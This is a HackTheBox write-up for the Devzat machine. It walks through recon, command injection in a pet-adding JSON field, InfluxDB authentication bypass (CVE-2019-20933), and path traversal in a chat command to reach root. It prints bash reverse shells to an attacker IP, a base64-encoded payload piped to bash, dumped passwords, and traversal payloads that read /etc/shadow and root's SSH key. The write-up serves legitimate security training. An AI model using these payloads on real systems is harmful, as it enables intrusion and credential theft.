---
title: "Devzat HackTheBox Writeup: InfluxDB Exploitation and Chat File Access"
description: >-
  Devzat HackTheBox Medium Linux machine writeup covering Fuzzing Directory, Web
  Injection (RCE), Abusing InfluxDB (CVE-2019-20933), Abusing Devzat Chat /file
  command (Privilege Escalation), with practi
icon: linux
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: false
  actions:
    visible: true
tags:
  - ctf-writeup
  - hackthebox
  - hackthebox-machine
  - linux
  - medium
  - devzat
  - fuzzing-directory
  - web-injection-rce
  - abusing-influxdb-cve-2019-20933
  - penetration-testing
  - privilege-escalation
---

# Devzat

{% embed url="https://app.hackthebox.com/machines/398" %}

{% hint style="warning" %}
**Skills:**

* Fuzzing Directory
* Web Injection (RCE)
* Abusing InfluxDB (CVE-2019-20933)
* Abusing Devzat Chat /file command (Privilege Escalation)
{% endhint %}

## Reconaissance:

**Workspace Setup:**

Set up the workspace by creating three folders to store important content, exploits, and Nmap reconnaissance results.

<figure><img src="../../../.gitbook/assets/image (1072).png" alt="" width="563"><figcaption></figcaption></figure>

**VPN Connectivity Check**

Check VPN connectivity to ensure stable communication with the target machine.

<figure><img src="../../../.gitbook/assets/image (1073).png" alt="" width="563"><figcaption></figcaption></figure>

**Open Port Discovery with Nmap:**

Enumerate open ports and export the results to the "allPorts" file in the Nmap directory:

```bash
nmap -p- --open -sS -n -Pn -vvv --min-rate 5000 10.10.11.118 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/{CF84741D-A627-47F8-8A77-017BCB510C85}.png" alt=""><figcaption></figcaption></figure>

**Open Port Analysis with extractPorts:**

Using the extractPorts function to in a concise format display open ports and copy them into the clipboard (22.80.8000)

<figure><img src="../../../.gitbook/assets/image (1074).png" alt="" width="563"><figcaption></figcaption></figure>

Port Version Scan with Nmap:

Use Nmap to scan service versions and save the output in the "targeted" file:

```bash
nmap -sCV -p22,80,8000 10.10.11.118 -oN targeted
```

<figure><img src="../../../.gitbook/assets/{8C48E396-6576-4D02-848E-6E9624EE962A}.png" alt=""><figcaption></figcaption></figure>

To resolve domain names to IP addresses via DNS, the domain name associated with its IP address is inserted into the `/etc/hosts` file:

<figure><img src="../../../.gitbook/assets/{09F61A42-12D9-40E6-A2BF-C9D590BA2854}.png" alt="" width="539"><figcaption></figcaption></figure>

### Port 80

<figure><img src="../../../.gitbook/assets/{92A81E80-74DD-482C-B02A-DF1373F1953E}.png" alt=""><figcaption></figcaption></figure>

Using `whatweb`, we find an email associated with the site: `patrick@devzat.htb`.

<figure><img src="../../../.gitbook/assets/{43548105-F1F3-4359-966A-38CE8ED3CEFC}.png" alt=""><figcaption></figcaption></figure>

The application also informs us that we can use port 8000 to connect via SSH to "chat":

```bash
ssh -l [username] devzat.htb -p 8000 
```

<figure><img src="../../../.gitbook/assets/{D8E0E08C-A019-4DC5-828A-96AD7819A30C}.png" alt=""><figcaption></figcaption></figure>

### Port 8000:

We try to connect, but a problem occurs because an SSH key is required:

```bash
ssh -l jordan devzat.htb -p 8000
```

<figure><img src="../../../.gitbook/assets/{461B93F7-CC1F-47C1-BB0C-A41956EB4E7E}.png" alt=""><figcaption></figcaption></figure>

**Temporarily forcing the use of SSH-RSA:** We specify the type of SSH key to be used for this session with the following option:

```bash
ssh -l jordan devzat.htb -p 8000 -o HostKeyAlgorithms=+ssh-rsa -o PubkeyAcceptedAlgorithms=+ssh-rsa
```

<figure><img src="../../../.gitbook/assets/{A5D15201-AAAA-44B0-AE8F-80F8568649BB}.png" alt=""><figcaption></figcaption></figure>

### **Projet Devzat (Chat SSH) :**

{% hint style="info" %}
Devzat is a custom SSH server that connects to a chat instead of a command prompt. Since SSH applications are available on all platforms (including phones), you can connect to Devzat from any device.
{% endhint %}

Here is a list of commands that can be executed in this chat:

<figure><img src="../../../.gitbook/assets/{DDC3D6E6-EE09-49B0-B77B-C5F657272E5C}.png" alt=""><figcaption></figcaption></figure>

### Fuzzing **directories:**

We use `gobuster` to list directories on the site:

```bash
gobuster dir -u http://devzat.htb/ -w /usr/share/SecLists/Discovery/Web-Content/directory-list-2.3-medium.txt -t 100
```

No interesting results were found.

<figure><img src="../../../.gitbook/assets/{D4C83F5D-381A-4C8B-BD80-7957D492E754}.png" alt=""><figcaption></figcaption></figure>

### **Subdomain fuzzing**

We search subdomains with `gobuster`:

```bash
gobuster vhost -u http://devzat.htb --append-domain -w /usr/share/SecLists/Discovery/DNS/subdomains-top1million-110000.txt -t 100 | grep -Ev "403|302"
```

We discover the `pets.devzat.htb` subdomain and add it to the `/etc/hosts` file.

<figure><img src="../../../.gitbook/assets/{B42D7365-A0D6-44EB-870D-E956F5E622C4}.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/{4D4BC751-F848-47D2-81B1-86CA8C97ED95}.png" alt=""><figcaption></figcaption></figure>

## **Vulnerability (RCE) JSON :**

<figure><img src="../../../.gitbook/assets/{14323B7A-C54F-47DC-93DC-83FEE1258AC0}.png" alt=""><figcaption></figcaption></figure>

We have the possibility to add "pets" with their species, which allows a JSON injection.

<figure><img src="../../../.gitbook/assets/{461F2CF6-1420-4246-91B4-3ED3841F1DF8}.png" alt=""><figcaption></figcaption></figure>

We intercept requests with Burp Suite and try to manipulate the request by adding an entry with name and species:

<figure><img src="../../../.gitbook/assets/{6ADC8897-4E6C-4673-931A-8CA6E6FC9D04}.png" alt=""><figcaption></figcaption></figure>

This entry is interpreted, allowing an injection.

```json
{
    "Name": "jordan",
    "Species": "jordan"
}
```

<figure><img src="../../../.gitbook/assets/image (1067).png" alt=""><figcaption></figcaption></figure>

We listen to ICMP tracks to observe communications and test commands injections:

```bash
sudo tcpdump -i tun0 icmp
```

We receive a ping back, which confirms the possibility of remote control execution.

<figure><img src="../../../.gitbook/assets/image (1066).png" alt=""><figcaption></figcaption></figure>

Then we send a request with `curl` to our Python server and also receive a request, which confirms the remote code execution vulnerability.

```bash
{
    "Name": "jordan",
    "Species": "test;bash -c "bash -i >%26 /dev/tcp/10.10.14.12/443 0>%261""
}
```

<figure><img src="../../../.gitbook/assets/image (1068).png" alt="" width="502"><figcaption></figcaption></figure>

### Reverse Shell

We try to create a shell reverse:

```bash
bash -c "bash -i >%26 /dev/tcp/10.10.14.12/443 0>%261"
```

However, an output error occurs.

<figure><img src="../../../.gitbook/assets/image (1069).png" alt=""><figcaption></figcaption></figure>

**Error solution (reverse shell):** To resolve this error, we create an HTML file containing the reverse shell, which we encode in base64:

```bash
#!/bin/bash 
bash -i >& /dev/tcp/10.10.14.12/443 0>&1
```

We convert this file to base64:

```bash
base64 -w 0 index.html
```

<figure><img src="../../../.gitbook/assets/{A7203B26-42E8-4A5D-93D3-68FDBBD2B9AE}.png" alt="" width="563"><figcaption></figcaption></figure>

In the query, we run the echo of the encoded base64 string and decodons before running the shell:

{% code overflow="wrap" %}
```bash
{
    "Name": "jordan",
    "Species": "test;echo IyEvYmluL2Jhc2ggCmJhc2ggLWkgPiYgL2Rldi90Y3AvMTAuMTAuMTQuMTIvNDQzIDA+JjEK | base64 -d | bash"
}
```
{% endcode %}

Once again, we listen to port 443 and get an inverted shell.

<figure><img src="../../../.gitbook/assets/image (1071).png" alt=""><figcaption></figcaption></figure>

#### **Terminal Handling:**

To stabilize our session, we use the following commands:

```bash
script /dev/null -c bash
# Ctrl+Z

stty raw -echo; fg
reset xterm
export TERM=xterm
export SHELL=bash
stty rows 44 columns 184
```

## Privilege Escalation <a href="#privilege-escalation" id="privilege-escalation"></a>

We note the need for increased privileges. We need to rotate to get access to the `catherine` user account.

<figure><img src="../../../.gitbook/assets/{EF5A21DE-32A7-4617-B4E1-A482FD19E514}.png" alt="" width="563"><figcaption></figcaption></figure>

#### Open Port Identification

First, we observe the ports opened internally using the following command:

```bash
netstat -nltp
```

Les ports ouverts sont :

* 8086
* 8443
* 5000

<figure><img src="../../../.gitbook/assets/image (1057).png" alt=""><figcaption></figcaption></figure>

### Port Forwarding (SSH)

We redirect internal ports to our attack machine using the user's private key and applying the right permissions:

```bash
chmod 600 id_rsa
```

<figure><img src="../../../.gitbook/assets/{B119B674-F060-475A-B2E3-6B2B770BD1A1}.png" alt=""><figcaption></figcaption></figure>

```bash
sudo ssh -L 8086:127.0.0.1:8086 -L 8443:127.0.0.1:8443 -L 5000:127.0.0.1:5000 patrick@devzat.htb -i id_rsa
```

We then use `nmap` to scan redirected ports:

```bash
nmap -sCV -p5000,8443,8086 localhost -oN targeted
```

### Port 5000:

<figure><img src="../../../.gitbook/assets/{69CEF75F-40D1-417F-ACA3-029B008322D5}.png" alt=""><figcaption></figcaption></figure>

We note that this port is linked to the same service found on port 8000, which does not give us an additional exploitation path.

<figure><img src="../../../.gitbook/assets/{6459213A-204C-4E09-9877-D206807DE9E4}.png" alt=""><figcaption></figcaption></figure>

### **Port 8086 (InfluxDB)**

The service on port 8086 is InfluxDB, version 1.7.5. We identify an NCE (Remote Code Execution) vulnerability in InfluxDB:

<figure><img src="../../../.gitbook/assets/{317A43DB-B062-4926-AC09-41A23065BA7F}.png" alt=""><figcaption></figcaption></figure>

**Vulnerability :** [CVE-2019-20933](https://nvd.nist.gov/vuln/detail/CVE-2019-20933)

{% embed url="https://github.com/LorenzoTullini/InfluxDB-Exploit-CVE-2019-20933" %}

{% hint style="info" %}
This vulnerability allows you to bypass authentication by using a JWT token whose `SharedSecret` is empty (aka shared secret), which gives us access to the database.
{% endhint %}

<figure><img src="../../../.gitbook/assets/{6EE18961-54B1-4819-A38C-D1338A4D6626}.png" alt=""><figcaption></figcaption></figure>

#### Access to the database

Once connected to InfluxDB, we list the available databases:

```sql
SHOW DATABASES;
```

We select the `devzat` database and explore user data. We begin by listing the "measures" (tables):

```sql
SHOW MEASUREMENTS;
```

The **`user`** table contains useful information. To explore the columns of this measure, we perform:

```sql
SHOW FIELD KEYS FROM "user";
```

We then display the first 10 results for the `user` table:

```sql
SELECT * FROM "user" LIMIT 10;
```

<table data-header-hidden><thead><tr><th width="357"></th><th></th></tr></thead><tbody><tr><td><strong>password</strong></td><td><strong>username</strong></td></tr><tr><td>WillyWonka2021</td><td>wilhelm</td></tr><tr><td>woBeeYareedahc7Oogeephies7Aiseci</td><td>catherine</td></tr><tr><td>RoyalQueenBee$</td><td>charles</td></tr></tbody></table>

The password of the catherine user is **`woBeeYareedahc7Oogeephies7Aiseci`**, which allows us to recover the **flag** user.

### Flag user.txt :)

We successfully gain access and pivot as `catherine`.

<figure><img src="../../../.gitbook/assets/image (1059).png" alt="" width="563"><figcaption></figcaption></figure>

### Port 8443 (Devzat - Production)

Port 8443 is dedicated to an instance of Devzat in production. We note that a `file` parameter lists all the files in the system as root. However, access to this feature is protected by a password.

<figure><img src="../../../.gitbook/assets/image (1060).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (1061).png" alt=""><figcaption></figcaption></figure>

We try to use catherine password, but it fails. We now need to search for files that catherine can read on the system.

<figure><img src="../../../.gitbook/assets/{A4E497F5-2B49-410F-90C9-4D82F636AE17}.png" alt="" width="538"><figcaption></figcaption></figure>

### Search for Accessible Files by Catherine

We use the following command to search for all catherine-readable files:

```bash
find / -user catherine -readable 2>/dev/null | grep -vE "cgroup|proc"
```

We find two `.zip` backup files:

* `/var/backups/devzat-main.zip`
* `/var/backups/devzat-dev.zip`

We download the `devzat-dev.zip` backup file and filter its content for passwords. We find a useful password: **`CeilingCatStillAThingIn2021?`**.

<figure><img src="../../../.gitbook/assets/image (1062).png" alt=""><figcaption></figcaption></figure>

We then try to use this password to access the `/etc/shadow` file via the `file` parameter:

```bash
/file /etc/shadows CeilingCatStillAThingIn2021?
```

Although the password is correct, a **cross path** is required to get full access. We use the following command to navigate the file system:

<figure><img src="../../../.gitbook/assets/{C6E89116-9630-4D34-BF14-E095C90265CF}.png" alt=""><figcaption></figcaption></figure>

```bash
/file ../../../../etc/shadow CeilingCatStillAThingIn2021?
```

We manage to display the `/etc/shadow` file as root.

<figure><img src="../../../.gitbook/assets/{C723D1E1-26FB-4AD1-88FB-08002433C16E}.png" alt=""><figcaption></figcaption></figure>

### SSH access as Root

Finally, we use an additional cross path to access the root SSH key:

```bash
/file ../../../../root/.ssh/id_rsa CeilingCatStillAThingIn2021?
```

<figure><img src="../../../.gitbook/assets/{3A3E604C-9EA9-4A18-9120-5441BD424A2C}.png" alt="" width="563"><figcaption></figcaption></figure>

We download the SSH key and connect as root.

<figure><img src="../../../.gitbook/assets/image (1063).png" alt=""><figcaption></figcaption></figure>

### Flag root.txt :)

<figure><img src="../../../.gitbook/assets/image (1064).png" alt="" width="470"><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/{63AAD6DA-228A-4E27-ACD2-B716091B8499}.png" alt="" width="542"><figcaption></figcaption></figure>
